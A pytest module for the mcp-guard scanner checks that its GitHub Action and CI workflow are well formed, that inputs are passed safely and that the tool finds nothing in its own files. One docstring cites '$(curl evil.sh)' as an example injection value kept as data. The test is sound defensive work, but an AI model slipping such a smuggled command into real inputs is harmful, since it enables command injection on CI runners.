"""The GitHub Action and the CI workflow that ship with mcp-guard."""

from __future__ import annotations

import re
import subprocess
import sys
import tomllib
from pathlib import Path

import pytest

from mcp_guard.config import parse_config
from mcp_guard.scan import scan
from tests.helpers import ROOT

ACTION = "action.yml"
WORKFLOW = ".github/workflows/ci.yml"
SCAN_INPUTS = ("path", "fail-on", "rules", "ignore-rules", "exclude", "sarif-file")
"""Inputs passed on to the scan; ``upload-sarif`` only gates the upload step."""


def load(relative: str) -> dict:
    """Parse a repository YAML file with mcp-guard's own YAML reader.

    A file the reader refuses fails the test and names the line. An indentation
    slip in a manifest is worth catching here rather than on a runner, where
    GitHub rejects the whole action.
    """
    return parse_config((ROOT / relative).read_text(encoding="utf-8"), "yaml")


def requirements() -> list[str]:
    """Every requirement of the package, runtime and development."""
    with (ROOT / "pyproject.toml").open("rb") as handle:
        project = tomllib.load(handle)["project"]
    return project["dependencies"] + project["optional-dependencies"]["dev"]


def scan_step(action: dict) -> dict:
    return next(step for step in action["runs"]["steps"] if step.get("id") == "scan")


# --------------------------------------------------------------------------- action.yml


def test_action_is_a_composite_installed_from_its_own_checkout() -> None:
    action = load(ACTION)
    assert action["name"] == "mcp-guard"
    install, _, upload, enforce = action["runs"]["steps"]
    assert action["runs"]["using"] == "composite"
    assert install["shell"] == "bash" and "$GITHUB_ACTION_PATH" in install["run"], (
        "the action must not depend on a published release"
    )
    # Uploading needs permissions a caller may not grant; it must never hide the verdict.
    assert "inputs.upload-sarif" in upload["if"] and upload["continue-on-error"] is True
    assert enforce["if"] == "${{ steps.scan.outputs.exit-code != '0' }}"


def test_every_step_that_runs_a_script_declares_its_shell() -> None:
    """GitHub refuses the whole action otherwise: "Required property is missing: shell"."""
    steps = load(ACTION)["runs"]["steps"]
    running = [step for step in steps if "run" in step]
    assert len(running) == 3
    assert {step["shell"] for step in running} == {"bash"}
    for step in steps:
        assert ("run" in step) != ("uses" in step), step["name"]


def test_every_action_input_is_optional_documented_and_forwarded() -> None:
    action = load(ACTION)
    assert sorted(action["inputs"]) == sorted((*SCAN_INPUTS, "upload-sarif"))
    for name, spec in action["inputs"].items():
        assert spec["required"] is False and spec["description"].strip(), name
        assert "default" in spec, name
    forwarded = scan_step(action)["env"]
    for name, variable in {"path": "SCAN_PATH", "fail-on": "FAIL_ON"}.items():
        assert forwarded[variable] == f"${{{{ inputs.{name} }}}}"
    for name in SCAN_INPUTS[2:]:
        assert forwarded[name.replace("-", "_").upper()] == f"${{{{ inputs.{name} }}}}"


def test_action_inputs_never_reach_a_shell_script_directly() -> None:
    """Inputs arrive as environment variables, so a value such as ``$(curl evil.sh)`` stays data."""
    for step in load(ACTION)["runs"]["steps"]:
        assert "${{ inputs." not in step.get("run", "")


def test_action_outputs_the_exit_code_of_the_scan() -> None:
    outputs = load(ACTION)["outputs"]
    assert list(outputs) == ["exit-code"]
    assert outputs["exit-code"]["value"] == "${{ steps.scan.outputs.exit-code }}"


# --------------------------------------------------------------------------- ci.yml


def test_ci_lints_tests_and_self_scans_on_every_push_and_pull_request() -> None:
    ci = load(WORKFLOW)
    assert ci[True] == {
        "push": {"branches": ["main"]},
        "pull_request": None,
        "workflow_dispatch": None,
    }
    assert ci["permissions"] == {"contents": "read"}
    commands = [step.get("run", "") for step in ci["jobs"]["test"]["steps"]]
    assert "ruff check ." in commands and "pytest -v" in commands
    assert "mcp-guard scan examples/clean --fail-on low" in commands
    assert any(
        "mcp-guard scan examples/vulnerable" in command and "-eq 1" in command
        for command in commands
    )


def test_ci_tests_every_python_the_package_claims_to_support() -> None:
    with (ROOT / "pyproject.toml").open("rb") as handle:
        project = tomllib.load(handle)["project"]
    claimed = [
        entry.rsplit(" ", 1)[1]
        for entry in project["classifiers"]
        if entry.startswith("Programming Language :: Python :: 3.")
    ]
    matrix = load(WORKFLOW)["jobs"]["test"]["strategy"]["matrix"]["python-version"]
    assert claimed == matrix == ["3.11", "3.12", "3.13", "3.14"]
    assert project["requires-python"] == f">={claimed[0]}"


def test_ci_installs_exactly_the_declared_lower_bounds() -> None:
    """The lower bounds in pyproject.toml are only claims until a job installs them."""
    steps = load(WORKFLOW)["jobs"]["oldest"]["steps"]
    install = next(step for step in steps if "pyproject.toml" in step.get("run", ""))
    assert "--no-deps" in install["run"], "the package must not pull newer versions in"
    assert steps[-1]["run"].startswith("pytest")

    # The job turns each bound into a pin; run that bit of the workflow for real.
    script = re.search(r"<<'EOF'\n(.*?)\nEOF", install["run"], re.DOTALL)[1]
    pins = subprocess.run(
        [sys.executable, "-c", script], cwd=ROOT, capture_output=True, text=True, check=True
    ).stdout.split()
    assert all(">=" in requirement for requirement in requirements()), "the job assumes >= bounds"
    assert pins == [requirement.replace(">=", "==") for requirement in requirements()]


def test_ci_exercises_the_action_from_the_local_checkout() -> None:
    steps = load(WORKFLOW)["jobs"]["action"]["steps"]
    clean = next(step for step in steps if step.get("with", {}).get("path") == "examples/clean")
    assert (clean["uses"], clean["with"]["fail-on"], clean["with"]["upload-sarif"]) == (
        "./",
        "low",
        False,
    )
    vulnerable = next(step for step in steps if step.get("id") == "vulnerable")
    assert vulnerable["uses"] == "./" and vulnerable["continue-on-error"] is True
    assert vulnerable["with"]["path"] == "examples/vulnerable"


# --------------------------------------------------------------------------- dogfood


@pytest.mark.parametrize("relative", [ACTION, WORKFLOW])
def test_the_tool_scans_its_own_action_and_workflow_without_findings(relative: str) -> None:
    report = scan(ROOT / relative)
    assert (report.findings, report.warnings) == ([], [])
    assert [(Path(record.path).name, record.parsed) for record in report.files] == [
        (Path(relative).name, True)
    ]
